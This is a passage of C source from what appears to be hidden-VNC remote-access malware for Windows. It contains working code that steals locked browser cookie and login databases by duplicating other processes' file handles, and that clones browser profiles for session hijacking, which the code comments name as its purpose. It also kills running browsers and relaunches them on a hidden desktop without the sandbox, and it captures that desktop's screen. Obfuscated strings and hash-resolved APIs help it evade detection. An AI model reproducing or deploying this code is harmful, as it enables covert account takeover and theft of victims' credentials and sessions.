    rmEnd(session);
    FreeLibrary(hRm);
    return result;
}

/* Read a locked file via handle hijacking:
   NtQuerySystemInformation → DuplicateHandle → CreateFileMapping → MapViewOfFile */
static uint8_t *hijack_read_file(const char *filepath, size_t *out_len) {
    *out_len = 0;

    /* Convert to wide string and canonicalize */
    wchar_t wide_path[MAX_PATH];
    if (!MultiByteToWideChar(CP_ACP, 0, filepath, -1, wide_path, MAX_PATH))
        return NULL;

    wchar_t canon[MAX_PATH];
    if (!GetFullPathNameW(wide_path, MAX_PATH, canon, NULL)) {
        wcsncpy(canon, wide_path, MAX_PATH - 1);
        canon[MAX_PATH - 1] = L'\0';
    }
    wpath_lower(canon);

    /* Use Restart Manager to narrow which PIDs to scan */
    DWORD target_pids[32];
    int npids = get_locking_pids(wide_path, target_pids, 32);

    /* Resolve NtQuerySystemInformation via PEB walk */
    fn_NtQuerySystemInformation pNtQuery = RESOLVE_API(HASH_NTDLL, HASH_NtQuerySystemInformation, fn_NtQuerySystemInformation);
    if (!pNtQuery) return NULL;

    /* Query all system handles — double buffer size until it fits */
    ULONG bufsz = 1024 * 1024;
    SYS_HANDLE_INFO_EX *hinfo = NULL;
    LONG status;

    for (int tries = 0; tries < 10; tries++) {
        hinfo = (SYS_HANDLE_INFO_EX *)malloc(bufsz);
        if (!hinfo) return NULL;
        status = pNtQuery(SYS_EXTENDED_HANDLE_INFO, hinfo, bufsz, NULL);
        if (status == 0) break;  /* STATUS_SUCCESS */
        free(hinfo);
        hinfo = NULL;
        if (status == NT_STATUS_INFO_LEN_MISMATCH) { bufsz *= 2; continue; }
        return NULL;
    }
    if (!hinfo) return NULL;

    uint8_t *result = NULL;
    DWORD my_pid = GetCurrentProcessId();

    for (ULONG_PTR i = 0; i < hinfo->NumberOfHandles; i++) {
        SYS_HANDLE_ENTRY_EX *e = &hinfo->Handles[i];
        DWORD pid = (DWORD)e->UniqueProcessId;

        if (pid == my_pid || pid < 8) continue;

        /* If Restart Manager gave us PIDs, only check those processes */
        if (npids > 0) {
            int match = 0;
            for (int p = 0; p < npids; p++)
                if (target_pids[p] == pid) { match = 1; break; }
            if (!match) continue;
        }

        HANDLE hProc = OpenProcess(PROCESS_DUP_HANDLE, FALSE, pid);
        if (!hProc) continue;

        HANDLE hDup = NULL;
        BOOL dup_ok = DuplicateHandle(hProc, (HANDLE)e->HandleValue,
            GetCurrentProcess(), &hDup, 0, FALSE, DUPLICATE_SAME_ACCESS);
        CloseHandle(hProc);
        if (!dup_ok || !hDup) continue;

        /* Filter to disk files only */
        if (GetFileType(hDup) != FILE_TYPE_DISK) {
            CloseHandle(hDup);
            continue;
        }

        /* Compare file paths */
        wchar_t hpath[MAX_PATH];
        DWORD plen = GetFinalPathNameByHandleW(hDup, hpath, MAX_PATH, 0);
        if (plen == 0 || plen >= MAX_PATH) {
            CloseHandle(hDup);
            continue;
        }

        wchar_t *cmp = hpath;
        if (wcsncmp(cmp, L"\\\\?\\", 4) == 0) cmp += 4;

        wchar_t lower[MAX_PATH];
        wcsncpy(lower, cmp, MAX_PATH - 1);
        lower[MAX_PATH - 1] = L'\0';
        wpath_lower(lower);

        if (wcscmp(lower, canon) != 0) {
            CloseHandle(hDup);
            continue;
        }

        /* Path matched — read file contents via memory mapping */
        LARGE_INTEGER fsz;
        if (!GetFileSizeEx(hDup, &fsz) || fsz.QuadPart == 0 ||
            fsz.QuadPart > 50LL * 1024 * 1024) {
            CloseHandle(hDup);
            continue;
        }

        HANDLE hMap = CreateFileMappingA(hDup, NULL, PAGE_READONLY, 0, 0, NULL);
        if (!hMap) { CloseHandle(hDup); continue; }

        void *view = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
        if (view) {
            size_t sz = (size_t)fsz.QuadPart;
            result = (uint8_t *)malloc(sz);
            if (result) {
                memcpy(result, view, sz);
                *out_len = sz;
            }
            UnmapViewOfFile(view);
        }

        CloseHandle(hMap);
        CloseHandle(hDup);
        if (result) break;
    }

    free(hinfo);
    return result;
}

/* Copy a single file with fallback chain:
   1. CopyFileA (fast, works if unlocked)
   2. Shared-mode read + manual copy (works for shared locks)
   3. Handle hijacking via DuplicateHandle + memory mapping (exclusive locks) */
static int clone_file(const char *src, const char *dst) {
    /* 1. Normal copy — fastest path */
    if (CopyFileA(src, dst, FALSE)) return 1;

    /* 2. Shared-mode read — handles FILE_SHARE_READ/WRITE/DELETE locks */
    HANDLE hSrc = CreateFileA(src, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hSrc != INVALID_HANDLE_VALUE) {
        HANDLE hDst = CreateFileA(dst, GENERIC_WRITE, 0,
            NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hDst != INVALID_HANDLE_VALUE) {
            char buf[65536];
            DWORD rd, wr;
            int ok = 1;
            while (ReadFile(hSrc, buf, sizeof(buf), &rd, NULL) && rd > 0) {
                if (!WriteFile(hDst, buf, rd, &wr, NULL) || wr != rd) {
                    ok = 0; break;
                }
            }
            CloseHandle(hDst);
            CloseHandle(hSrc);
            if (ok) return 1;
        } else {
            CloseHandle(hSrc);
        }
    }

    /* 3. Handle hijacking — for exclusively-locked files (Chrome Cookies, Login Data, etc.) */
    size_t data_len = 0;
    uint8_t *data = hijack_read_file(src, &data_len);
    if (data && data_len > 0) {
        HANDLE hDst = CreateFileA(dst, GENERIC_WRITE, 0,
            NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hDst != INVALID_HANDLE_VALUE) {
            DWORD written;
            BOOL wok = WriteFile(hDst, data, (DWORD)data_len, &written, NULL);
            CloseHandle(hDst);
            free(data);
            if (wok && written == (DWORD)data_len) {
                VNC_LOG("[hVNC] hijack_read_file: %s (%zu bytes)\n", src, data_len);
                return 1;
            }
        } else {
            free(data);
        }
    }

    return 0;  /* All methods failed — skip file (non-fatal) */
}

/* Recursively clone a directory, skipping large cache dirs */
static int clone_directory(const char *src_dir, const char *dst_dir, int depth) {
    if (depth > 8) return 0;  /* prevent infinite recursion */

    CreateDirectoryA(dst_dir, NULL);

    char search[MAX_PATH];
    snprintf(search, MAX_PATH, "%s\\*", src_dir);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return 0;

    int count = 0;
    do {
        if (fd.cFileName[0] == '.' &&
            (fd.cFileName[1] == '\0' ||
             (fd.cFileName[1] == '.' && fd.cFileName[2] == '\0')))
            continue;

        if (should_skip_clone(fd.cFileName)) continue;

        char sp[MAX_PATH], dp[MAX_PATH];
        snprintf(sp, MAX_PATH, "%s\\%s", src_dir, fd.cFileName);
        snprintf(dp, MAX_PATH, "%s\\%s", dst_dir, fd.cFileName);

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            count += clone_directory(sp, dp, depth + 1);
        } else {
            /* Skip files > 50 MB */
            LARGE_INTEGER fsize;
            fsize.LowPart  = fd.nFileSizeLow;
            fsize.HighPart = fd.nFileSizeHigh;
            if (fsize.QuadPart > 50LL * 1024 * 1024) continue;

            if (clone_file(sp, dp)) count++;
        }
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
    return count;
}

/* Clone browser profile for session hijacking.
   Returns 1 on success (clone_dir filled), 0 on failure. */
static int hvnc_clone_browser_profile(const char *browser_exe,
                                       char *clone_dir, size_t clone_dir_len) {
    vnc_init_browser_profiles();
    const char *profile_sub = NULL;
    for (int i = 0; browser_profile_map[i].exe; i++) {
        if (_stricmp(browser_exe, browser_profile_map[i].exe) == 0) {
            profile_sub = browser_profile_map[i].profile_subpath;
            break;
        }
    }
    if (!profile_sub) return 0;

    char local_appdata[MAX_PATH];
    if (!GetEnvironmentVariableA("LOCALAPPDATA", local_appdata, MAX_PATH))
        return 0;

    char src_profile[MAX_PATH];
    snprintf(src_profile, MAX_PATH, "%s\\%s", local_appdata, profile_sub);

    if (GetFileAttributesA(src_profile) == INVALID_FILE_ATTRIBUTES) {
        VNC_LOG("[hVNC] Browser profile not found: %s\n", src_profile);
        return 0;
    }

    char temp_dir[MAX_PATH];
    GetTempPathA(MAX_PATH, temp_dir);
    snprintf(clone_dir, clone_dir_len, "%s_hc_%s", temp_dir, browser_exe);

    VNC_LOG("[hVNC] Cloning profile: %s -> %s\n", src_profile, clone_dir);

    DWORD t0 = GetTickCount();
    int files = clone_directory(src_profile, clone_dir, 0);
    DWORD elapsed = GetTickCount() - t0;
    VNC_LOG("[hVNC] Cloned %d files in %lu ms\n", files, elapsed);

    /* Delete singleton locks from clone */
    char lock[MAX_PATH];
    snprintf(lock, MAX_PATH, "%s\\SingletonLock", clone_dir);
    DeleteFileA(lock);
    snprintf(lock, MAX_PATH, "%s\\SingletonSocket", clone_dir);
    DeleteFileA(lock);
    snprintf(lock, MAX_PATH, "%s\\SingletonCookie", clone_dir);
    DeleteFileA(lock);

    return 1;
}

/* ── App path resolution ─────────────────────────────────────────── */

static char _vnc_app_brave[96], _vnc_app_chrome[96], _vnc_app_ff[64], _vnc_app_edge[96];
static const char *_vnc_app_exes[4] = { "brave.exe", "chrome.exe", "firefox.exe", "msedge.exe" };
static int _vnc_apps_init = 0;

static void vnc_init_app_paths(void) {
    if (_vnc_apps_init) return;
    obf_decrypt_to(OBF_BRAVE_EXE_PATH, _vnc_app_brave, sizeof(_vnc_app_brave));
    obf_decrypt_to(OBF_CHROME_EXE_PATH, _vnc_app_chrome, sizeof(_vnc_app_chrome));
    obf_decrypt_to(OBF_FIREFOX_EXE_PATH, _vnc_app_ff, sizeof(_vnc_app_ff));
    obf_decrypt_to(OBF_EDGE_EXE_PATH, _vnc_app_edge, sizeof(_vnc_app_edge));
    _vnc_apps_init = 1;
}

static int hvnc_resolve_app_path(const char *name, char *buf, size_t buf_len) {
    vnc_init_app_paths();
    const char *known_subs[] = { _vnc_app_brave, _vnc_app_chrome, _vnc_app_ff, _vnc_app_edge };

    for (int i = 0; i < 4; i++) {
        if (_stricmp(name, _vnc_app_exes[i]) != 0) continue;

        /* Try Program Files, Program Files (x86), LocalAppData */
        const char *roots[] = { "ProgramFiles", "ProgramFiles(x86)", "LOCALAPPDATA" };
        for (int r = 0; r < 3; r++) {
            char root[MAX_PATH];
            DWORD len = GetEnvironmentVariableA(roots[r], root, MAX_PATH);
            if (len == 0 || len >= MAX_PATH) continue;
            snprintf(buf, buf_len, "%s\\%s", root, known_subs[i]);
            if (GetFileAttributesA(buf) != INVALID_FILE_ATTRIBUTES)
                return 1;
        }
    }
    return 0;
}

static int hvnc_launch_process(vnc_state_t *vnc, const char *cmdline, int clone_session) {
    if (!vnc->hidden_desktop || !vnc->job_object) return -1;

    /* Resolve bare browser names to full paths */
    char resolved[MAX_PATH];
    char final_cmdline[2048];
    const char *actual_cmdline = cmdline;

    if (hvnc_resolve_app_path(cmdline, resolved, MAX_PATH)) {
        VNC_LOG("[hVNC] Resolved '%s' -> '%s'\n", cmdline, resolved);

        /* Chromium browsers (Brave, Chrome, Edge) use a single-process
           model — if already running on the real desktop, a bare launch
           just signals the existing instance.  Force an independent
           instance with --user-data-dir pointed at a temp directory. */
        static const char *chromium_exes[] = {
            "brave.exe", "chrome.exe", "msedge.exe", NULL
        };
        int is_chromium = 0;
        for (int i = 0; chromium_exes[i]; i++) {
            if (_stricmp(cmdline, chromium_exes[i]) == 0) {
                is_chromium = 1;
                break;
            }
        }

        if (is_chromium) {
            char temp_dir[MAX_PATH];
            GetTempPathA(MAX_PATH, temp_dir);

            /* Kill existing instances of this browser on the real desktop.
               Chromium's process singleton detection causes the new instance
               to delegate to the existing one (exit code 21) even with a
               different --user-data-dir. */
            {
                wchar_t exe_w[64];
                MultiByteToWideChar(CP_ACP, 0, cmdline, -1, exe_w, 64);
                HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
                if (snap != INVALID_HANDLE_VALUE) {
                    PROCESSENTRY32W pe;
                    pe.dwSize = sizeof(pe);
                    int killed = 0;
                    if (Process32FirstW(snap, &pe)) {
                        do {
                            if (_wcsicmp(pe.szExeFile, exe_w) == 0) {
                                HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE,
                                                           pe.th32ProcessID);
                                if (hProc) {
                                    TerminateProcess(hProc, 0);
                                    CloseHandle(hProc);
                                    killed++;
                                }
                            }
                        } while (Process32NextW(snap, &pe));
                    }
                    CloseHandle(snap);
                    if (killed > 0) {
                        VNC_LOG("[hVNC] Killed %d existing '%s' process(es)\n",
                                killed, cmdline);
                        Sleep(1000);  /* let processes clean up */
                    }
                }
            }

            /* Session hijacking: clone the real browser profile */
            char user_data_dir[MAX_PATH];
            if (clone_session) {
                if (hvnc_clone_browser_profile(cmdline, user_data_dir, MAX_PATH)) {
                    VNC_LOG("[hVNC] Using cloned profile for session hijacking\n");
                } else {
                    VNC_LOG("[hVNC] Profile clone failed, using empty profile\n");
                    snprintf(user_data_dir, MAX_PATH, "%s_hd_%s", temp_dir, cmdline);
                }
            } else {
                snprintf(user_data_dir, MAX_PATH, "%s_hd_%s", temp_dir, cmdline);
            }

            /* Delete stale SingletonLock/SingletonSocket */
            {
                char lock_path[MAX_PATH];
                snprintf(lock_path, MAX_PATH, "%s\\SingletonLock", user_data_dir);
                DeleteFileA(lock_path);
                snprintf(lock_path, MAX_PATH, "%s\\SingletonSocket", user_data_dir);
                DeleteFileA(lock_path);
                snprintf(lock_path, MAX_PATH, "%s\\SingletonCookie", user_data_dir);
                DeleteFileA(lock_path);
            }

            snprintf(final_cmdline, sizeof(final_cmdline),
                     "\"%s\" --user-data-dir=\"%s\" --no-first-run --no-default-browser-check"
                     " --start-maximized --disable-gpu --no-sandbox"
                     " --disable-features=CalculateNativeWinOcclusion",
                     resolved, user_data_dir);
        } else {
            snprintf(final_cmdline, sizeof(final_cmdline), "\"%s\"", resolved);
        }
        actual_cmdline = final_cmdline;
    }

    hvnc_launch_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.desktop = vnc->hidden_desktop;
    ctx.job_object = vnc->job_object;
    memcpy(ctx.desktop_name, vnc->desktop_name, sizeof(ctx.desktop_name));

    if (!to_wide(actual_cmdline, ctx.cmdline_w, 1024)) return -1;

    /* Spawn a dedicated thread to launch the process.  This thread
       has no windows, so SetThreadDesktop will succeed. */
    HANDLE hThread = CreateThread(NULL, 0, hvnc_launcher_thread, &ctx, 0, NULL);
    if (!hThread) {
        VNC_LOG("[hVNC] Failed to create launcher thread: %lu\n", GetLastError());
        return -1;
    }

    /* Wait for the launcher to finish.  May take 10+ seconds if
       it needs to wait for Chromium child process window creation. */
    WaitForSingleObject(hThread, 15000);
    CloseHandle(hThread);

    if (ctx.result != 0) {
        VNC_LOG("[hVNC] Launcher failed for '%s': error %lu\n", cmdline, ctx.error);
        return -1;
    }

    VNC_LOG("[hVNC] Launched on hidden desktop: %s\n", cmdline);
    return 0;
}

static void hvnc_cleanup(vnc_state_t *vnc) {
    if (vnc->job_object) {
        TerminateJobObject(vnc->job_object, 0);
        CloseHandle(vnc->job_object);
        vnc->job_object = NULL;
    }
    if (vnc->hidden_desktop) {
        CloseDesktop(vnc->hidden_desktop);
        vnc->hidden_desktop = NULL;
    }
    VNC_LOG("[hVNC] Cleanup complete\n");
}

/* ── hVNC: fix taskbar position to bottom of screen ───────────────── */

/* Returns 1 if taskbar is now at the bottom, 0 if not found or failed */
static int hvnc_fix_taskbar_position(int screen_w, int screen_h) {
    HWND tray = FindWindowW(L"Shell_TrayWnd", NULL);
    if (!tray) return 0;

    RECT tr;
    GetWindowRect(tray, &tr);
    int taskbar_h = tr.bottom - tr.top;
    if (taskbar_h <= 0 || taskbar_h > screen_h / 2) taskbar_h = 48;

    /* Already at bottom? */
    if (tr.top >= screen_h - taskbar_h - 5 && tr.left <= 2 &&
        (tr.right - tr.left) >= screen_w - 5)
        return 1;

    VNC_LOG("[hVNC] Taskbar at (%ld,%ld,%ld,%ld) h=%d, hiding (Win11 can't move)\n",
            tr.left, tr.top, tr.right, tr.bottom, taskbar_h);

    /* Windows 11 XAML taskbar ignores SetWindowPos/SHAppBarMessage on
       hidden desktops.  The only reliable approach: HIDE the Windows
       taskbar entirely.  The dashboard has its own toolbar with
       Explorer/Chrome/Brave/Edge/Run quick-launch buttons. */

    /* Hide the main taskbar window and all secondary taskbar windows */
    ShowWindow(tray, SW_HIDE);

    /* Also hide the Windows 11 secondary taskbar (if multi-monitor) */
    HWND secondary = FindWindowW(L"Shell_SecondaryTrayWnd", NULL);
    while (secondary) {
        ShowWindow(secondary, SW_HIDE);
        secondary = FindWindowExW(NULL, secondary, L"Shell_SecondaryTrayWnd", NULL);
    }

    /* Set work area to full screen since taskbar is hidden */
    RECT work_area = { 0, 0, screen_w, screen_h };
    SystemParametersInfoW(SPI_SETWORKAREA, 0, &work_area, SPIF_SENDCHANGE);

    VNC_LOG("[hVNC] Taskbar hidden, work area set to full screen %dx%d\n",
            screen_w, screen_h);

    /* Return 1 so we don't keep retrying */
    return 1;
}

/* ── hVNC: reset cursor to arrow (suppress spinning circles) ──────── */

static void hvnc_reset_cursor(void) {
    /* Load the standard arrow cursor and set it as current.
       This cancels any "app starting" (spinning) cursor feedback
       that Windows shows when a click triggers a slow response. */
    HCURSOR arrow = LoadCursorA(NULL, IDC_ARROW);
    if (arrow) SetCursor(arrow);
}

/* ── hVNC: force windows to repaint before capture ────────────────── */

static BOOL CALLBACK hvnc_repaint_callback(HWND hwnd, LPARAM lParam) {
    (void)lParam;
    if (IsWindowVisible(hwnd)) {
        RedrawWindow(hwnd, NULL, NULL,
                     RDW_INVALIDATE | RDW_UPDATENOW | RDW_ALLCHILDREN);
    }
    return TRUE;
}

/* ── Screen capture -> JPEG ───────────────────────────────────────── */

static int capture_frame_jpeg(vnc_state_t *vnc, int quality, jpeg_buffer_t *out, int *out_w, int *out_h) {
    HDC hdc_screen = NULL;
    HDC hdc_mem = NULL;
    HBITMAP hbm = NULL;
    HBITMAP hbm_old = NULL;
    uint8_t *pixels = NULL;
    int ret = -1;
    int width, height;
    BITMAPINFOHEADER bi;

    /* hVNC: force all windows on the hidden desktop to repaint so that
       BitBlt captures fresh content (DWM does not composite non-input
       desktops automatically). */
    if (vnc->is_hvnc) {
        EnumWindows(hvnc_repaint_callback, 0);
    }

    hdc_screen = GetDC(NULL);
    if (!hdc_screen) {
        VNC_LOG("[capture] GetDC(NULL) failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Use SM_CXSCREEN/SM_CYSCREEN which returns resolution consistent
       with the thread's DPI awareness context.  The hVNC capture thread
       is set to Per-Monitor DPI-aware, so this returns physical pixels
       matching GetWindowRect/WindowFromPoint/PrintWindow. */
    width = GetSystemMetrics(SM_CXSCREEN);
    height = GetSystemMetrics(SM_CYSCREEN);
    if (width <= 0 || height <= 0) {
        VNC_LOG("[capture] Screen dimensions are %dx%d — cannot capture\n", width, height);
        goto cleanup;
    }

    /* One-time log of actual capture resolution */
    {
        static int logged_res = 0;
        if (!logged_res) {
            VNC_LOG("[capture] Capture resolution: %dx%d (HORZRES=%d VERTRES=%d)\n",
                    width, height,
                    GetDeviceCaps(hdc_screen, HORZRES),
                    GetDeviceCaps(hdc_screen, VERTRES));
            logged_res = 1;
        }
    }

    hdc_mem = CreateCompatibleDC(hdc_screen);
    if (!hdc_mem) {
        VNC_LOG("[capture] CreateCompatibleDC failed: %lu\n", GetLastError());
        goto cleanup;
    }

    hbm = CreateCompatibleBitmap(hdc_screen, width, height);
    if (!hbm) {
        VNC_LOG("[capture] CreateCompatibleBitmap(%dx%d) failed: %lu\n", width, height, GetLastError());
        goto cleanup;
    }

    hbm_old = (HBITMAP)SelectObject(hdc_mem, hbm);

    if (vnc->is_hvnc) {
        /* Hidden desktops have no display surface, so BitBlt from the
           screen DC fails (ERROR_INVALID_HANDLE).  Instead, fill the
           bitmap with the desktop background and composite each visible
           window using PrintWindow, which sends WM_PRINT and works
           regardless of whether a display driver backs the desktop. */
        HBRUSH bg = CreateSolidBrush(GetSysColor(COLOR_DESKTOP));
        RECT fill_rc = {0, 0, width, height};
        FillRect(hdc_mem, &fill_rc, bg);
        DeleteObject(bg);

        /* Collect visible windows into an array (top-to-bottom Z-order),
           then paint them bottom-to-top so topmost windows occlude.
           Skip tiny windows (<10px) and limit to 32 windows max for
           performance — hidden desktops typically have few windows. */
        HWND win_stack[32];
        int win_count = 0;
        {
            HWND cur = GetTopWindow(NULL);
            while (cur && win_count < 32) {
                if (IsWindowVisible(cur)) {
                    RECT wr;
                    GetWindowRect(cur, &wr);
                    int ww = wr.right - wr.left;
                    int wh = wr.bottom - wr.top;
                    if (ww > 10 && wh > 10) {
                        win_stack[win_count++] = cur;
                    }
                }
                cur = GetWindow(cur, GW_HWNDNEXT);
            }
        }

        /* Diagnostic: dump all windows every 100 frames */
        {
            static int diag_counter = 0;
            if ((diag_counter % 100) == 0) {
                VNC_LOG("[diag] === Window dump (frame %d, %d visible) ===\n",
                        diag_counter, win_count);
                for (int wi = 0; wi < win_count; wi++) {
                    char cls[128] = {0};
                    GetClassNameA(win_stack[wi], cls, sizeof(cls));
                    RECT wr;
                    GetWindowRect(win_stack[wi], &wr);
                    VNC_LOG("[diag]  [%d] hwnd=%p class='%s' rect=(%d,%d,%d,%d) %dx%d\n",
                            wi, (void*)win_stack[wi], cls,
                            wr.left, wr.top, wr.right, wr.bottom,
                            wr.right - wr.left, wr.bottom - wr.top);
                }
                /* Also dump ALL top-level windows (including invisible) */
                VNC_LOG("[diag] === All top-level windows ===\n");
                HWND cur = GetTopWindow(NULL);
                int total = 0;
                while (cur && total < 50) {
                    char cls[128] = {0};
                    GetClassNameA(cur, cls, sizeof(cls));
                    RECT wr;
                    GetWindowRect(cur, &wr);
                    BOOL vis = IsWindowVisible(cur);
                    VNC_LOG("[diag]  hwnd=%p class='%s' vis=%d rect=(%d,%d,%d,%d)\n",
                            (void*)cur, cls, vis,
                            wr.left, wr.top, wr.right, wr.bottom);
                    cur = GetWindow(cur, GW_HWNDNEXT);
                    total++;
                }
            }
            diag_counter++;
        }

        /* Paint bottom-to-top (reverse of the collected order).
           Use PrintWindow first; if it returns an all-white/blank
           result (common with Chromium), fall back to BitBlt from
           the window's own DC. */
        for (int wi = win_count - 1; wi >= 0; wi--) {
            RECT wr;
            GetWindowRect(win_stack[wi], &wr);
            int ww = wr.right - wr.left;
            int wh = wr.bottom - wr.top;
            SetViewportOrgEx(hdc_mem, wr.left, wr.top, NULL);

            BOOL pw_ok = PrintWindow(win_stack[wi], hdc_mem, 0x00000002 /* PW_RENDERFULLCONTENT */);

            /* Check if PrintWindow produced a blank (all-white) result
               by sampling a few pixels from the center of the window.
               If blank, try BitBlt from the window's DC as fallback. */
            if (pw_ok && ww > 100 && wh > 100) {
                COLORREF c1 = GetPixel(hdc_mem, ww / 3, wh / 3);
                COLORREF c2 = GetPixel(hdc_mem, ww / 2, wh / 2);
                COLORREF c3 = GetPixel(hdc_mem, ww * 2 / 3, wh * 2 / 3);
                if (c1 == 0x00FFFFFF && c2 == 0x00FFFFFF && c3 == 0x00FFFFFF) {
                    /* All sampled pixels are white — PrintWindow gave blank.
                       Try BitBlt from the window DC (works for some apps
                       whose compositors don't respond to WM_PRINT). */
                    HDC hdc_win = GetDC(win_stack[wi]);
                    if (hdc_win) {
                        BitBlt(hdc_mem, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
                        ReleaseDC(win_stack[wi], hdc_win);
                        static int logged_bitblt = 0;
                        if (!logged_bitblt) {
                            char cls[128] = {0};
                            GetClassNameA(win_stack[wi], cls, sizeof(cls));
                            VNC_LOG("[diag] PrintWindow blank for '%s', used BitBlt fallback\n", cls);
                            logged_bitblt = 1;
                        }
                    }
                }
            }

            if (!pw_ok) {
                /* PrintWindow failed entirely — try BitBlt as well */
                HDC hdc_win = GetDC(win_stack[wi]);
                if (hdc_win) {
                    BitBlt(hdc_mem, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
                    ReleaseDC(win_stack[wi], hdc_win);
                }
                char cls[128] = {0};
                GetClassNameA(win_stack[wi], cls, sizeof(cls));
                VNC_LOG("[diag] PrintWindow FAILED for '%s' err=%lu, used BitBlt\n",
                        cls, GetLastError());
            }
        }
        if (win_count > 0) SetViewportOrgEx(hdc_mem, 0, 0, NULL);
    } else {
        /* Regular VNC: BitBlt from the real screen DC */
        if (!BitBlt(hdc_mem, 0, 0, width, height, hdc_screen, 0, 0, SRCCOPY)) {
            VNC_LOG("[capture] BitBlt failed: %lu\n", GetLastError());
            goto cleanup;
        }
    }

    SelectObject(hdc_mem, hbm_old);

    /* Get pixels as top-down RGB (biHeight negative = top-down) */
    memset(&bi, 0, sizeof(bi));
    bi.biSize = sizeof(BITMAPINFOHEADER);
    bi.biWidth = width;
    bi.biHeight = -height;  /* top-down */
    bi.biPlanes = 1;
    bi.biBitCount = 24;
    bi.biCompression = BI_RGB;

    DWORD row_size = ((width * 3 + 3) & ~3);
    DWORD pixel_size = row_size * (DWORD)height;
    pixels = (uint8_t *)malloc(pixel_size);
    if (!pixels) goto cleanup;

    if (!GetDIBits(hdc_mem, hbm, 0, (UINT)height, pixels,
                   (BITMAPINFO *)&bi, DIB_RGB_COLORS)) {
        VNC_LOG("[capture] GetDIBits failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Compress BGR pixels to JPEG via TurboJPEG (no BGR→RGB swap needed).
       GDI rows are 4-byte aligned; pass row_size as pitch so tjCompress2
       correctly handles the padding. */
    {
        static tjhandle tj = NULL;
        if (!tj) tj = tjInitCompress();
        if (!tj) goto cleanup;

        unsigned long maxSize = tjBufSize(width, height, TJSAMP_420);
        out->len = 0;
        if (out->cap < maxSize) {
            uint8_t *nb = (uint8_t *)realloc(out->data, maxSize);
            if (!nb) goto cleanup;
            out->data = nb;
            out->cap = maxSize;
        }

        unsigned long jpegSize = (unsigned long)out->cap;
        unsigned char *jpegBuf = out->data;
        int rc = tjCompress2(tj, pixels,
            width, (int)row_size,  /* width, pitch (4-byte aligned row stride) */
            height, TJPF_BGR,      /* GDI 24-bit is BGR natively */
            &jpegBuf, &jpegSize,
            TJSAMP_420, quality,
            TJFLAG_FASTDCT | TJFLAG_NOREALLOC);
        if (rc != 0) goto cleanup;
        out->data = jpegBuf;
        out->len = (size_t)jpegSize;
    }

    *out_w = width;
    *out_h = height;
    ret = 0;

cleanup:
    if (pixels) free(pixels);
    if (hbm) DeleteObject(hbm);
    if (hdc_mem) DeleteDC(hdc_mem);
    if (hdc_screen) ReleaseDC(NULL, hdc_screen);

    return ret;
}

/* ── Raw pixel capture (for tiled path) ───────────────────────────── */

/* PrintWindow a single window with BitBlt fallback for blank results */
static void hvnc_print_window(HWND hwnd, HDC hdc_mem) {
    RECT wr;
    GetWindowRect(hwnd, &wr);
    int ww = wr.right - wr.left;
    int wh = wr.bottom - wr.top;
    SetViewportOrgEx(hdc_mem, wr.left, wr.top, NULL);

    BOOL pw_ok = PrintWindow(hwnd, hdc_mem, 0x00000002 /* PW_RENDERFULLCONTENT */);

    if (pw_ok && ww > 100 && wh > 100) {
        COLORREF c1 = GetPixel(hdc_mem, ww / 3, wh / 3);
        COLORREF c2 = GetPixel(hdc_mem, ww / 2, wh / 2);
        COLORREF c3 = GetPixel(hdc_mem, ww * 2 / 3, wh * 2 / 3);
        if (c1 == 0x00FFFFFF && c2 == 0x00FFFFFF && c3 == 0x00FFFFFF) {
            HDC hdc_win = GetDC(hwnd);
            if (hdc_win) {
                BitBlt(hdc_mem, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
                ReleaseDC(hwnd, hdc_win);
            }
        }
    } else if (!pw_ok) {
        HDC hdc_win = GetDC(hwnd);
        if (hdc_win) {
            BitBlt(hdc_mem, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
            ReleaseDC(hwnd, hdc_win);
        }
    }

    SetViewportOrgEx(hdc_mem, 0, 0, NULL);
}

static int capture_raw_pixels(vnc_state_t *vnc, tile_grid_t *grid) {
    int width, height;

    /* GDI path — no DXGI dirty rects, use full CRC32 */
    grid->use_dxgi_dirty = 0;

    width = GetSystemMetrics(SM_CXSCREEN);
    height = GetSystemMetrics(SM_CYSCREEN);
    if (width <= 0 || height <= 0) return -1;

    { static int logged = 0; if (!logged) { VNC_LOG("[capture-tiled] Resolution: %dx%d\n", width, height); logged = 1; } }

    if (vnc->is_hvnc) {
        /* ── hVNC: persistent DIB + selective window capture ──────── */

        /* Conditional redraw: force repaint once after input, then throttle.
           EnumWindows+RedrawWindow is expensive (~5ms for all windows),
           so only call it once per input burst, not every frame. */
        DWORD now = GetTickCount();
        static DWORD last_repaint_input_tick = 0;
        if ((now - vnc->last_input_tick) < 100 &&
            vnc->last_input_tick != last_repaint_input_tick) {
            EnumWindows(hvnc_repaint_callback, 0);
            last_repaint_input_tick = vnc->last_input_tick;
        }

        /* Ensure persistent 32-bit BGRA DIB section */
        tile_grid_ensure_dib(grid, width, height);
        if (!grid->persist_hdc || !grid->persist_dib_bits) return -1;

        /* Enumerate visible windows (top-to-bottom Z-order) */
        HWND win_stack[32];
        int win_count = 0;
        {
            HWND cur = GetTopWindow(NULL);
            while (cur && win_count < 32) {
                if (IsWindowVisible(cur)) {
                    RECT wr;
                    GetWindowRect(cur, &wr);
                    int ww = wr.right - wr.left;
                    int wh = wr.bottom - wr.top;
                    if (ww > 10 && wh > 10)
                        win_stack[win_count++] = cur;
                }
                cur = GetWindow(cur, GW_HWNDNEXT);
            }
        }

        /* Determine if we need a full composite or selective capture */
        int need_full = 0;
